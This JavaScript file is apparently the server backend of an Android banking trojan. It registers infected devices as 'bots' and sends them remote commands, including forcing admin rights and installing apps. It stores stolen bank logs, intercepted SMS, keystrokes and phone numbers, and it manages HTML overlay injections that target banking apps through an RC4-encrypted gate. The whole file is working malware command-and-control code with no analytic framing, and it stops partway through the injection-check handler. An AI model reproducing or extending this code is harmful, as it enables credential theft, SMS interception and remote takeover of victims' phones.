const express = require('express');
const cors = require('cors');
const fs = require('fs');
const http = require('http');
const path = require('path');
const { WebSocketServer } = require('ws');

loadEnvFile(path.join(__dirname, '..', '.env'));

function loadEnvFile(filePath) {
  if (!fs.existsSync(filePath)) {
    return;
  }

  const lines = fs.readFileSync(filePath, 'utf8').split(/\r?\n/);
  for (const rawLine of lines) {
    const line = String(rawLine || '').trim();
    if (!line || line.startsWith('#')) {
      continue;
    }

    const eqIndex = line.indexOf('=');
    if (eqIndex <= 0) {
      continue;
    }

    const key = line.slice(0, eqIndex).trim();
    let value = line.slice(eqIndex + 1).trim();
    if (
      (value.startsWith('"') && value.endsWith('"')) ||
      (value.startsWith("'") && value.endsWith("'"))
    ) {
      value = value.slice(1, -1);
    }

    if (!(key in process.env)) {
      process.env[key] = value;
    }
  }
}

const API_PORT = Number(process.env.API_PORT || 4000);
const VNC_PORT = Number(process.env.VNC_PORT || 9000);
const GATE_KEY = process.env.GATE_KEY || 'phoenix-local-key';
const GATE_KEYS = Array.from(
  new Set(
    [
      GATE_KEY,
      ...(process.env.GATE_KEYS || '')
        .split(',')
        .map((x) => x.trim())
        .filter(Boolean),
      'phoenix-local-key',
      'phoenix',
    ].filter(Boolean),
  ),
);
const REQUIRE_REST_PASSWORD = process.env.REQUIRE_REST_PASSWORD === '1';
const REST_PASSWORD = process.env.REST_PASSWORD || '';
const REQUIRE_MODULE_READY = (process.env.REQUIRE_MODULE_READY || '1') === '1';

const globalState = globalThis;
if (!globalState.__phoenixMemoryBackendState) {
  globalState.__phoenixMemoryBackendState = createInitialState();
}
const state = globalState.__phoenixMemoryBackendState;

function createInitialState() {
  return {
    sequence: {
      botKey: 1,
      gesture: 1,
    },
    bots: new Map(),
    botSettings: new Map(),
    logsBank: [],
    logsSMS: new Map(),
    keylogger: new Map(),
    logsBotsSMS: new Map(),
    logsListApplications: new Map(),
    logsPhoneNumber: new Map(),
    injections: new Map(),
    uploadedApps: new Map(),
    gestures: new Map(),
    vncConnections: new Map(),
    settings: {
      saveID: randomString(15),
      arrayUrl: '',
      timeInject: '10',
      timeCC: '20',
      timeMail: '30',
      timeProtect: '50',
      updateTableBots: '5',
      pushTitle: '',
      pushText: '',
    },
  };
}

function nowMySqlDate() {
  const d = new Date();
  const pad = (v) => String(v).padStart(2, '0');
  return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ${pad(d.getHours())}:${pad(d.getMinutes())}`;
}

function nowDisplayDateTime() {
  const d = new Date();
  const pad = (v) => String(v).padStart(2, '0');
  return `${pad(d.getDate())}-${pad(d.getMonth() + 1)}-${d.getFullYear()} ${pad(d.getHours())}:${pad(d.getMinutes())}:${pad(d.getSeconds())}`;
}

function randomString(length) {
  const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let out = '';
  for (let i = 0; i < length; i += 1) {
    out += chars[Math.floor(Math.random() * chars.length)];
  }
  return out;
}

function stableString(v) {
  if (v === undefined || v === null) {
    return '';
  }
  return String(v);
}

function normalizeIp(ip) {
  return stableString(ip).replace(/^::ffff:/, '').trim();
}

function normalizeFlag(value, fallback = '0') {
  const raw = value === undefined || value === null || value === '' ? fallback : value;
  const normalized = stableString(raw).trim().toLowerCase();
  if (normalized === '1' || normalized === 'true' || normalized === 'yes' || normalized === 'on' || normalized === 'enabled') {
    return '1';
  }
  if (normalized === '0' || normalized === 'false' || normalized === 'no' || normalized === 'off' || normalized === 'disabled') {
    return '0';
  }
  return stableString(fallback) === '1' ? '1' : '0';
}

function safeJsonParse(raw, fallback = null) {
  try {
    return JSON.parse(raw);
  } catch {
    return fallback;
  }
}

function base64Encode(input) {
  return Buffer.from(stableString(input), 'utf8').toString('base64');
}

function base64Decode(input) {
  try {
    return Buffer.from(stableString(input), 'base64').toString('utf8');
  } catch {
    return '';
  }
}

function decodeRestParams(paramsRaw) {
  if (!paramsRaw) {
    return null;
  }
  try {
    const normalized = stableString(paramsRaw).replace(/ /g, '+');
    const decoded = Buffer.from(normalized, 'base64').toString('utf8');
    return JSON.parse(decoded);
  } catch {
    return null;
  }
}

function ensureBotSettings(idbot) {
  const existing = state.botSettings.get(idbot);
  if (existing) {
    return existing;
  }
  const created = {
    idbot,
    hideSMS: '0',
    lockDevice: '0',
    offSound: '0',
    keylogger: '1',
    activeInjection: 'null',
  };
  state.botSettings.set(idbot, created);
  return created;
}

function getBot(idbot) {
  return state.bots.get(idbot) || null;
}

function resolveGateBotId(payload, reqIp) {
  const source = payload && typeof payload === 'object' ? payload : {};
  const directCandidates = [source.id, source.idbot, source.bot, source.ID];
  for (const candidate of directCandidates) {
    const id = stableString(candidate);
    if (id) {
      return id;
    }
  }

  const normalizedReqIp = normalizeIp(reqIp);
  if (!normalizedReqIp) {
    return '';
  }

  for (const [id, conn] of state.vncConnections.entries()) {
    if (normalizeIp(conn && conn.ip ? conn.ip : '') === normalizedReqIp) {
      return stableString(id);
    }
  }

  let newestBot = null;
  for (const bot of state.bots.values()) {
    if (normalizeIp(bot.ip) !== normalizedReqIp) {
      continue;
    }
    if (!newestBot || new Date(bot.lastconnect).getTime() > new Date(newestBot.lastconnect).getTime()) {
      newestBot = bot;
    }
  }
  return newestBot ? stableString(newestBot.idbot) : '';
}

function createBot({ idbot, ip, android, tag, country, operator, model }) {
  const now = new Date();
  const bot = {
    id_key: state.sequence.botKey,
    idbot,
    ip: normalizeIp(ip),
    operator: stableString(operator),
    phoneNumber: '',
    model: stableString(model),
    android: stableString(android),
    TAG: stableString(tag || 'test'),
    country: stableString(country || '').toLowerCase(),
    lastconnect: now,
    date_infection: nowMySqlDate(),
    commands: '',
    banks: '',
    comment: base64Encode(''),
    statProtect: '0',
    statScreen: '0',
    statAccessibility: '0',
    statSMS: '0',
    statCards: '0',
    statBanks: '0',
    statMails: '0',
    activeDevice: '',
    timeWorking: '',
    statDownloadModule: '0',
    statAdmin: '1',
    updateSettings: '1',
    locale: '',
    batteryLevel: '0',
    statUnknownInstall: '0',
    statExternal: '0',
    statDrawOver: '0',
    statAutoAdmin: '0',
  };

  state.sequence.botKey += 1;
  state.bots.set(idbot, bot);
  ensureBotSettings(idbot);
  return bot;
}

function upsertBotFromWs(idbot, ip) {
  const normalizedId = stableString(idbot);
  if (!normalizedId) {
    return null;
  }

  const existing = getBot(normalizedId);
  if (existing) {
    existing.ip = normalizeIp(ip || existing.ip);
    existing.lastconnect = new Date();
    if (!existing.model) {
      existing.model = 'unknown';
    }
    if (!existing.android) {
      existing.android = 'unknown';
    }
    if (!existing.TAG) {
      existing.TAG = 'ws';
    }
    return existing;
  }

  return createBot({
    idbot: normalizedId,
    ip: normalizeIp(ip),
    android: 'unknown',
    tag: 'ws',
    country: '',
    operator: '',
    model: 'unknown',
  });
}

function secondsSince(dateValue) {
  const date = dateValue instanceof Date ? dateValue : new Date(dateValue);
  return Math.max(0, Math.floor((Date.now() - date.getTime()) / 1000));
}

function botToListResponse(bot) {
  return {
    id: stableString(bot.idbot),
    version: stableString(bot.android),
    tag: stableString(bot.TAG),
    ip: stableString(bot.ip),
    commands: stableString(bot.commands),
    country: stableString(bot.country),
    banks: stableString(bot.banks),
    lastConnect: stableString(secondsSince(bot.lastconnect)),
    dateInfection: stableString(bot.date_infection),
    comment: stableString(bot.comment || ''),
    statScreen: normalizeFlag(bot.statScreen),
    statAccessibility: normalizeFlag(bot.statAccessibility),
    statProtect: normalizeFlag(bot.statProtect),
    statBanks: normalizeFlag(bot.statBanks),
    statModule: normalizeFlag(bot.statDownloadModule),
    statAdmin: normalizeFlag(bot.statAdmin),
    model: stableString(bot.model),
  };
}

function botToFullResponse(bot) {
  return {
    id: stableString(bot.idbot),
    version: stableString(bot.android),
    tag: stableString(bot.TAG),
    country: stableString(bot.country),
    banks: stableString(bot.banks),
    lastConnect: stableString(secondsSince(bot.lastconnect)),
    dateInfection: stableString(bot.date_infection),
    ip: stableString(bot.ip),
    operator: stableString(bot.operator),
    model: stableString(bot.model),
    phoneNumber: stableString(bot.phoneNumber),
    commands: stableString(bot.commands),
    comment: stableString(bot.comment),
    statProtect: normalizeFlag(bot.statProtect),
    statScreen: normalizeFlag(bot.statScreen),
    statAccessibility: normalizeFlag(bot.statAccessibility),
    statSMS: normalizeFlag(bot.statSMS),
    statCards: normalizeFlag(bot.statCards),
    statBanks: normalizeFlag(bot.statBanks),
    statMails: normalizeFlag(bot.statMails),
    statUnknownInstall: normalizeFlag(bot.statUnknownInstall),
    statExternal: normalizeFlag(bot.statExternal),
    statDrawOver: normalizeFlag(bot.statDrawOver),
    activeDevice: stableString(bot.activeDevice),
    timeWorking: stableString(bot.timeWorking),
    statDownloadModule: normalizeFlag(bot.statDownloadModule),
    statAdmin: normalizeFlag(bot.statAdmin),
    statLogs: state.logsSMS.has(bot.idbot) ? '1' : '0',
    statLogsSmsSaved: state.logsBotsSMS.has(bot.idbot) ? '1' : '0',
    statLogsApp: state.logsListApplications.has(bot.idbot) ? '1' : '0',
    statLogsNumber: state.logsPhoneNumber.has(bot.idbot) ? '1' : '0',
    statLogsKeylogger: state.keylogger.has(bot.idbot) ? '1' : '0',
    locale: stableString(bot.locale),
    batteryLevel: stableString(bot.batteryLevel),
    updateSettings: stableString(bot.updateSettings),
  };
}

function splitCsvList(raw) {
  return stableString(raw)
    .split(',')
    .map((x) => x.trim())
    .filter(Boolean);
}

function matchSortingBots(bots, sorting, countrycode, findbyid, findbybank) {
  const sort = stableString(sorting || '000000000000').padEnd(12, '0');
  let result = [...bots];

  const onlineFilter = sort[0] === '1';
  const offlineFilter = sort[1] === '1';
  const deadFilter = sort[2] === '1';
  const hasBanksFilter = sort[3] === '1';
  const noBanksFilter = sort[4] === '1';
  const statBanksFilter = sort[5] === '1';
  const statCardsFilter = sort[6] === '1';
  const statMailsFilter = sort[7] === '1';
  const countryFilter = sort[8] === '1' && stableString(countrycode).length > 1;
  const idFilter = sort[9] === '1' && stableString(findbyid).length > 1;
  const filterByBank = sort[11] === '1' && stableString(findbybank).length > 1;

  if (onlineFilter) {
    result = result.filter((bot) => secondsSince(bot.lastconnect) <= 120);
  }
  if (offlineFilter) {
    result = result.filter((bot) => {
      const sec = secondsSince(bot.lastconnect);
      return sec >= 121 && sec <= 144000;
    });
  }
  if (deadFilter) {
    result = result.filter((bot) => secondsSince(bot.lastconnect) >= 144001);
  }
  if (hasBanksFilter) {
    result = result.filter((bot) => stableString(bot.banks) !== '');
  }
  if (noBanksFilter) {
    result = result.filter((bot) => stableString(bot.banks) === '');
  }
  if (statBanksFilter) {
    result = result.filter((bot) => stableString(bot.statBanks) === '1');
  }
  if (statCardsFilter) {
    result = result.filter((bot) => stableString(bot.statCards) === '1');
  }
  if (statMailsFilter) {
    result = result.filter((bot) => stableString(bot.statMails) === '1');
  }
  if (countryFilter) {
    const normalized = stableString(countrycode).toLowerCase();
    result = result.filter((bot) => stableString(bot.country).toLowerCase() === normalized);
  }
  if (idFilter) {
    result = result.filter((bot) => stableString(bot.idbot) === stableString(findbyid));
  }
  if (filterByBank) {
    const banks = splitCsvList(findbybank);
    result = result.filter((bot) => {
      const installed = stableString(bot.banks).toLowerCase();
      return banks.some((bank) => installed.includes(bank.toLowerCase()));
    });
  }

  return result;
}

function restResponse(res, payload) {
  if (typeof payload === 'string') {
    res.type('text/plain').send(payload);
    return;
  }
  res.type('text/plain').send(JSON.stringify(payload));
}

function getModulePath() {
  return path.resolve(__dirname, '..', '..', 'module', 'module.apk');
}

function getInstalledAppPath(appName) {
  return path.resolve(__dirname, '..', '..', 'backend', 'files', 'apps', appName);
}

function ensureArrayMap(map, key) {
  if (!map.has(key)) {
    map.set(key, []);
  }
  return map.get(key);
}

function gateRc4(key, inputBuffer) {
  const keyBuffer = Buffer.from(stableString(key), 'utf8');
  const s = new Uint8Array(256);
  for (let i = 0; i < 256; i += 1) {
    s[i] = i;
  }

  let j = 0;
  for (let i = 0; i < 256; i += 1) {
    j = (j + s[i] + keyBuffer[i % keyBuffer.length]) % 256;
    const tmp = s[i];
    s[i] = s[j];
    s[j] = tmp;
  }

  const out = Buffer.alloc(inputBuffer.length);
  let i = 0;
  j = 0;
  for (let n = 0; n < inputBuffer.length; n += 1) {
    i = (i + 1) % 256;
    j = (j + s[i]) % 256;
    const tmp = s[i];
    s[i] = s[j];
    s[j] = tmp;
    const k = s[(s[i] + s[j]) % 256];
    out[n] = inputBuffer[n] ^ k;
  }

  return out;
}

function gateEncrypt(plainText, key) {
  const crypted = gateRc4(key, Buffer.from(stableString(plainText), 'utf8'));
  const hex = crypted.toString('hex');
  return Buffer.from(hex, 'utf8').toString('base64');
}

function gateDecrypt(cipherText, key) {
  try {
    const hex = Buffer.from(stableString(cipherText), 'base64').toString('utf8');
    const payload = Buffer.from(hex, 'hex');
    return gateRc4(key, payload).toString('utf8');
  } catch {
    return '';
  }
}

function gateDecryptWithKnownKeys(cipherText) {
  for (const key of GATE_KEYS) {
    const decrypted = gateDecrypt(cipherText, key);
    const parsed = safeJsonParse(decrypted, null);
    if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
      return { payload: parsed, key };
    }
  }
  return { payload: {}, key: GATE_KEY };
}

function getBotCommandPayload(bot) {
  if (!bot) {
    return '{"this":"no_command"}';
  }

  if (bot.commands) {
    const cmd = bot.commands;
    bot.commands = '';
    return JSON.stringify({ this: '~commands~', data: cmd });
  }

  if (bot.statAdmin === '0' && bot.statScreen === '1' && bot.statAutoAdmin === '0') {
    bot.statAutoAdmin = '1';
    return JSON.stringify({ this: '~commands~', data: 'eyJuYW1lIjoic3RhcnRBZG1pbiJ9' });
  }

  if (bot.updateSettings === '1') {
    const settings = ensureBotSettings(bot.idbot);
    bot.updateSettings = '0';
    return JSON.stringify({
      this: '~mySettings~',
      hideSMS: stableString(settings.hideSMS),
      lockDevice: stableString(settings.lockDevice),
      offSound: stableString(settings.offSound),
      keylogger: stableString(settings.keylogger),
      activeInjection: stableString(settings.activeInjection),
    });
  }

  return '{"this":"no_command"}';
}

function getGlobalSettingsPayload(saveId) {
  if (stableString(saveId) !== stableString(state.settings.saveID)) {
    return JSON.stringify({
      this: '~settings~',
      saveID: stableString(state.settings.saveID),
      arrayUrl: stableString(state.settings.arrayUrl),
      timeInject: stableString(state.settings.timeInject),
      timeProtect: stableString(state.settings.timeProtect),
      timeCC: stableString(state.settings.timeCC),
      timeMail: stableString(state.settings.timeMail),
    });
  }
  return '0';
}

function parseVncBody(rawBody) {
  if (Buffer.isBuffer(rawBody)) {
    return parseVncBody(rawBody.toString('utf8'));
  }
  if (typeof rawBody === 'object' && rawBody !== null) {
    return rawBody;
  }
  if (!rawBody) {
    return {};
  }
  const asJson = safeJsonParse(rawBody, null);
  if (asJson) {
    return asJson;
  }
  if (typeof rawBody === 'string' && rawBody.includes('=')) {
    const obj = {};
    for (const part of rawBody.split('&')) {
      const [k, v] = part.split('=');
      if (!k) {
        continue;
      }
      obj[decodeURIComponent(k)] = decodeURIComponent(v || '');
    }
    return obj;
  }
  return {};
}

function parseRequestPayload(req) {
  const query = req && req.query && typeof req.query === 'object' ? req.query : {};
  const body = parseVncBody(req ? req.body : null);
  return {
    ...query,
    ...body,
  };
}

function renameVariables(data, renames) {
  if (Array.isArray(data)) {
    for (const item of data) {
      renameVariables(item, renames);
    }
    return;
  }

  if (data && typeof data === 'object') {
    for (const originalKey of Object.keys(data)) {
      const value = data[originalKey];
      const newKey = renames[originalKey];
      if (newKey && newKey !== originalKey) {
        data[newKey] = value;
        delete data[originalKey];
      }
      renameVariables(data[newKey || originalKey], renames);
    }
  }
}

const renameMap = {
  height: 'h',
  width: 'w',
  image: 'img',
  vnc: 'v',
  boundsInScreen: 's',
  left: 'l',
  right: 'r',
  top: 't',
  bottom: 'b',
  centerx: 'x',
  centery: 'y',
  text: 'tx',
  description: 'd',
  child: 'c',
  level: 'lv',
  blackscreen: 'bl',
  screen: 'sc',
  clickable: 'cl',
  editable: 'e',
  longclickable: 'lc',
  info: 'i',
};

const apiApp = express();
apiApp.use(cors());
apiApp.use(express.urlencoded({ extended: false, limit: '50mb' }));
apiApp.use(express.json({ limit: '50mb' }));
apiApp.use(
  express.text({
    limit: '50mb',
    type: (req) => {
      const contentType = stableString(req.headers && req.headers['content-type']).toLowerCase();
      return !contentType || contentType.startsWith('text/plain');
    },
  }),
);

function handleRestapi(req, res) {
  const requestPayload = parseRequestPayload(req);
  const params = decodeRestParams(requestPayload.params);
  if (!params || typeof params !== 'object') {
    restResponse(res, { error: 'invalid params' });
    return;
  }

  if (REQUIRE_REST_PASSWORD && stableString(params.password) !== REST_PASSWORD) {
    restResponse(res, { error: 'unauthorized' });
    return;
  }

  const allBots = () => Array.from(state.bots.values());

  switch (params.request) {
    case 'getBotsFull': {
      const bot = getBot(stableString(params.idbot));
      if (!bot) {
        restResponse(res, { error: 'No Exist IDBOT' });
        return;
      }
      restResponse(res, botToFullResponse(bot));
      return;
    }

    case 'getBots': {
      const currentPage = Math.max(1, Number(params.currentPage || 1));
      const botsPerPage = Math.max(1, Number(params.botsperpage || 10));
      const sorting = stableString(params.sorting || '000000000000');
      const orderOldest = sorting[10] === '1';

      let list = matchSortingBots(
        allBots(),
        sorting,
        stableString(params.countrycode || ''),
        stableString(params.findbyid || ''),
        stableString(params.findbybank || ''),
      );

      list.sort((a, b) => {
        if (orderOldest) {
          return a.id_key - b.id_key;
        }
        return b.id_key - a.id_key;
      });

      const pages = Math.max(1, Math.ceil(list.length / botsPerPage));
      const start = (currentPage - 1) * botsPerPage;
      const paged = list.slice(start, start + botsPerPage).map(botToListResponse);

      restResponse(res, {
        bots: paged,
        pages: stableString(pages),
        currentPage: stableString(currentPage),
      });
      return;
    }

    case 'deleteBots': {
      const ids = splitCsvList(params.idbot);
      for (const idbot of ids) {
        state.bots.delete(idbot);
        state.botSettings.delete(idbot);
        state.logsSMS.delete(idbot);
        state.keylogger.delete(idbot);
        state.logsBotsSMS.delete(idbot);
        state.logsListApplications.delete(idbot);
        state.logsPhoneNumber.delete(idbot);
        state.gestures.delete(idbot);
        state.logsBank = state.logsBank.filter((x) => x.idbot !== idbot);
      }
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'mainStats': {
      const tag = stableString(params.tag || 'ALL');
      const botList = allBots().filter((bot) => tag === 'ALL' || stableString(bot.TAG) === tag);

      let online = 0;
      let offline = 0;
      let dead = 0;
      for (const bot of botList) {
        const sec = secondsSince(bot.lastconnect);
        if (sec <= 120) {
          online += 1;
        } else if (sec <= 144000) {
          offline += 1;
        } else {
          dead += 1;
        }
      }

      const banks = state.logsBank.filter((log) => tag === 'ALL' || stableString(log.tag) === tag).length;

      restResponse(res, {
        bots: stableString(botList.length),
        online: stableString(online),
        offline: stableString(offline),
        dead: stableString(dead),
        banks: stableString(banks),
      });
      return;
    }

    case 'botsSetCommand': {
      const ids = splitCsvList(params.idbot);
      const command = stableString(params.command || '');
      for (const idbot of ids) {
        const bot = getBot(idbot);
        if (bot) {
          bot.commands = command;
        }
      }
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'installapp': {
      const app = stableString(params.app);
      const ids = splitCsvList(params.idbot);
      const data = stableString(params.data || '');
      if (app && data) {
        state.uploadedApps.set(app, data);
      }

      const command = base64Encode(JSON.stringify({ name: 'installApp', app }));
      for (const idbot of ids) {
        const bot = getBot(idbot);
        if (bot) {
          bot.commands = command;
        }
      }

      restResponse(res, { message: 'ok' });
      return;
    }

    case 'editComment': {
      const bot = getBot(stableString(params.idbot));
      if (bot) {
        bot.comment = stableString(params.comment || '');
      }
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'editGlobalSettings': {
      state.settings = {
        saveID: randomString(15),
        arrayUrl: stableString(params.arrayUrl),
        timeInject: stableString(params.timeInject),
        timeCC: stableString(params.timeCC),
        timeMail: stableString(params.timeMail),
        timeProtect: stableString(params.timeProtect),
        updateTableBots: stableString(params.updateTableBots),
        pushTitle: stableString(params.pushTitle),
        pushText: stableString(params.pushText),
      };
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'getGlobalSettings': {
      restResponse(res, {
        arrayUrl: stableString(state.settings.arrayUrl),
        timeInject: stableString(state.settings.timeInject),
        timeCC: stableString(state.settings.timeCC),
        timeMail: stableString(state.settings.timeMail),
        timeProtect: stableString(state.settings.timeProtect),
        updateTableBots: stableString(state.settings.updateTableBots),
        pushTitle: stableString(state.settings.pushTitle),
        pushText: stableString(state.settings.pushText),
        key: stableString(GATE_KEY),
        version: 'memory-backend',
      });
      return;
    }

    case 'editBotSettings': {
      const idbot = stableString(params.idbot);
      const bot = getBot(idbot);
      const settings = ensureBotSettings(idbot);
      settings.hideSMS = stableString(params.hideSMS || settings.hideSMS);
      settings.lockDevice = stableString(params.lockDevice || settings.lockDevice);
      settings.offSound = stableString(params.offSound || settings.offSound);
      settings.keylogger = stableString(params.keylogger || settings.keylogger);
      settings.activeInjection = stableString(params.activeInjection || settings.activeInjection);
      if (bot) {
        bot.updateSettings = '1';
      }
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'getBotSettings': {
      const idbot = stableString(params.idbot);
      const settings = ensureBotSettings(idbot);
      const bot = getBot(idbot);
      restResponse(res, {
        hideSMS: stableString(settings.hideSMS),
        lockDevice: stableString(settings.lockDevice),
        offSound: stableString(settings.offSound),
        keylogger: stableString(settings.keylogger),
        activeInjection: stableString(settings.activeInjection),
        banks: bot ? stableString(bot.banks) : '',
      });
      return;
    }

    case 'getLogsBank': {
      const idbot = stableString(params.idbot || '');
      const tag = stableString(params.tag || '');
      const result = state.logsBank.filter((log) => {
        if (idbot && stableString(log.idbot) !== idbot) {
          return false;
        }
        if (tag && stableString(log.tag) !== tag) {
          return false;
        }
        return true;
      });
      restResponse(res, { logsBanks: result.map((x) => ({ ...x })) });
      return;
    }

    case 'getLogsCC': {
      restResponse(res, { logsCCs: [] });
      return;
    }

    case 'getLogsMail': {
      restResponse(res, { logsMails: [] });
      return;
    }

    case 'editCommentLogsBank':
    case 'editCommentLogsCC':
    case 'editCommentLogsMail': {
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'deleteLogsBank':
    case 'deleteLogsCC':
    case 'deleteLogsMail': {
      const ids = splitCsvList(params.idinj);
      state.logsBank = state.logsBank.filter((item) => !ids.includes(stableString(item.idinj)));
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'getHtmlInjection': {
      const dataInjections = Array.from(state.injections.values()).map((inj) => ({
        app: inj.app,
        html: '1',
        icon: inj.icon,
        status: inj.status,
        name: inj.name,
        cat: inj.cat,
      }));
      restResponse(res, { dataInjections });
      return;
    }

    case 'getHtmlFileOfInject': {
      const app = stableString(params.app);
      const inj = state.injections.get(app);
      restResponse(res, { html: inj ? stableString(inj.html) : '' });
      return;
    }

    case 'changeStatusInj': {
      const app = stableString(params.app);
      const inj = state.injections.get(app);
      if (!inj) {
        restResponse(res, { error: 'App not found' });
        return;
      }
      inj.status = inj.status === '1' ? '0' : '1';
      restResponse(res, { message: inj.status });
      return;
    }

    case 'addHtmlInjection': {
      const app = stableString(params.app);
      if (!app) {
        restResponse(res, { error: 'App is required' });
        return;
      }
      if (state.injections.has(app)) {
        restResponse(res, { error: 'App Exist' });
        return;
      }
      state.injections.set(app, {
        app,
        html: stableString(params.html),
        icon: stableString(params.icon),
        status: '0',
        name: stableString(params.name || 'NULL'),
        cat: stableString(params.cat || 'NULL'),
      });
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'deleteHtmlInjection': {
      state.injections.delete(stableString(params.app));
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'getLogsSMS': {
      const idbot = stableString(params.idbot);
      const sms = state.logsSMS.get(idbot);
      if (!sms || sms.length === 0) {
        restResponse(res, { error: 'No exist' });
        return;
      }
      restResponse(res, { sms: sms.map((x) => ({ ...x })) });
      return;
    }

    case 'deleteLogsSMS': {
      state.logsSMS.set(stableString(params.idbot), []);
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'getLogsKeylogger': {
      const idbot = stableString(params.idbot);
      const logs = state.keylogger.get(idbot);
      if (!logs || logs.length === 0) {
        restResponse(res, { error: 'No exist' });
        return;
      }
      restResponse(res, logs);
      return;
    }

    case 'deleteLogsKeylogger': {
      state.keylogger.set(stableString(params.idbot), []);
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'getlogsListApplications': {
      const idbot = stableString(params.idbot);
      const data = state.logsListApplications.get(idbot);
      if (!data) {
        restResponse(res, { error: 'No exist' });
        return;
      }
      const decoded = base64Decode(data);
      const lines = decoded
        .split(':end:')
        .map((x) => x.trim())
        .filter(Boolean)
        .map((line) => base64Encode(line));
      restResponse(res, lines);
      return;
    }

    case 'getLogsBotsSmsSaved': {
      const idbot = stableString(params.idbot);
      const data = state.logsBotsSMS.get(idbot);
      if (!data) {
        restResponse(res, { error: 'No exist' });
        return;
      }
      const decoded = base64Decode(data);
      const lines = decoded
        .split(':end:')
        .map((x) => x.trim())
        .filter(Boolean)
        .map((line) => base64Encode(line));
      restResponse(res, lines);
      return;
    }

    case 'dellogsListApplications': {
      state.logsListApplications.delete(stableString(params.idbot));
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'getlogsPhoneNumber': {
      const idbot = stableString(params.idbot);
      const data = state.logsPhoneNumber.get(idbot);
      if (!data) {
        restResponse(res, { error: 'No exist' });
        return;
      }
      const decoded = base64Decode(data);
      const lines = decoded
        .split(':end:')
        .map((x) => x.trim())
        .filter(Boolean)
        .map((line) => base64Encode(line));
      restResponse(res, lines);
      return;
    }

    case 'deletelogsPhoneNumber': {
      state.logsPhoneNumber.delete(stableString(params.idbot));
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'deleteLogsBotsSmsSaved': {
      state.logsBotsSMS.delete(stableString(params.idbot));
      restResponse(res, { message: 'ok' });
      return;
    }

    case 'startUpdateCommand': {
      restResponse(res, { msg: 'Update completed' });
      return;
    }

    default:
      restResponse(res, { error: 'msg' });
  }
}

function handleGate(req, res) {
  const requestPayload = parseRequestPayload(req);
  const operation = stableString(requestPayload.action);
  const encryptedData = stableString(requestPayload.data);
  const requestIp = normalizeIp(req.ip);
  let payload = {};
  let usedGateKey = GATE_KEY;
  if (encryptedData) {
    const resolvedPayload = gateDecryptWithKnownKeys(encryptedData);
    payload = resolvedPayload.payload;
    usedGateKey = resolvedPayload.key;
  }

  console.log(
    `[gate] action=${operation || 'unknown'} ip=${requestIp || 'unknown'} hasData=${encryptedData ? 1 : 0} key=${usedGateKey}`,
  );

  let responsePayload = '';

  switch (operation) {
    case 'checkAP': {
      responsePayload = '~I~';
      break;
    }

    case 'registration': {
      const idbot = resolveGateBotId(payload, requestIp);
      if (!idbot) {
        const payloadKeys = payload && typeof payload === 'object' ? Object.keys(payload).join(',') : '-';
        responsePayload = 'no_reg';
        console.log(`[gate] registration rejected id=empty ip=${requestIp || 'unknown'} keys=${payloadKeys || '-'}`);
        break;
      }
      const existing = getBot(idbot);
      if (existing) {
        existing.ip = requestIp || existing.ip;
        existing.lastconnect = new Date();
        existing.android = stableString(payload.android || existing.android);
        existing.TAG = stableString(payload.tag || existing.TAG || 'test');
        existing.country = stableString(payload.country || existing.country).toLowerCase();
        existing.operator = stableString(payload.operator || existing.operator);
        existing.model = stableString(payload.model || existing.model);
      } else {
        createBot({
          idbot,
          ip: requestIp,
          android: payload.android,
          tag: payload.tag || 'test',
          country: payload.country,
          operator: payload.operator,
          model: payload.model,
        });
      }
      responsePayload = 'ok';
      console.log(`[gate] registration ok id=${idbot} ip=${requestIp || 'unknown'}`);
      break;
    }

    case 'botcheck': {
      const idbot = resolveGateBotId(payload, requestIp);
      const bot = idbot ? getBot(idbot) || upsertBotFromWs(idbot, requestIp) : null;
      if (!bot) {
        responsePayload = '||no||';
        break;
      }

      bot.ip = requestIp || bot.ip;
      bot.lastconnect = new Date();
      bot.phoneNumber = stableString(payload.number || bot.phoneNumber);
      bot.statAdmin = normalizeFlag(payload.statAdmin, bot.statAdmin);
      bot.statProtect = stableString(payload.statProtect || bot.statProtect);
      bot.statScreen = normalizeFlag(payload.statScreen, bot.statScreen);
      bot.statAccessibility = normalizeFlag(
        payload.statAccessibilty !== undefined ? payload.statAccessibilty : payload.statAccessibility,
        bot.statAccessibility,
      );
      bot.statSMS = normalizeFlag(payload.statSMS, bot.statSMS);
      bot.statCards = stableString(payload.statCards || bot.statCards);
      bot.statBanks = stableString(payload.statBanks || bot.statBanks);
      bot.statMails = stableString(payload.statMails || bot.statMails);
      bot.activeDevice = stableString(payload.activeDevice || bot.activeDevice);
      bot.timeWorking = stableString(payload.timeWorking || bot.timeWorking);
      bot.statDownloadModule = normalizeFlag(payload.statDownloadModule, bot.statDownloadModule);
      bot.statUnknownInstall = normalizeFlag(payload.statUnknownInstall, bot.statUnknownInstall);
      bot.statExternal = normalizeFlag(payload.statExternal, bot.statExternal);
      bot.statDrawOver = normalizeFlag(payload.statDrawOver, bot.statDrawOver);
      bot.locale = stableString(payload.locale || bot.locale);
      bot.batteryLevel = stableString(payload.batteryLevel || bot.batteryLevel);

      if (REQUIRE_MODULE_READY && bot.statDownloadModule !== '1') {
        responsePayload = '||youNeedMoreResources||';
        break;
      }

      const settingsPayload = getGlobalSettingsPayload(stableString(payload.idSettings));
      if (settingsPayload !== '0') {
        responsePayload = settingsPayload;
      } else {
        responsePayload = getBotCommandPayload(bot);
      }
      break;
    }

    case 'injcheck': {
      const idbot = resolveGateBotId(payload, requestIp);
      const bot = idbot ? getBot(idbot) || upsertBotFromWs(idbot, requestIp) : null;
      if (!bot) {
        responsePayload = '||no||';
        break;
      }
      const apps = stableString(payload.apps || '');
      const appList = apps.split(':').map((x) => x.trim()).filter(Boolean);

      let allInjections = '';
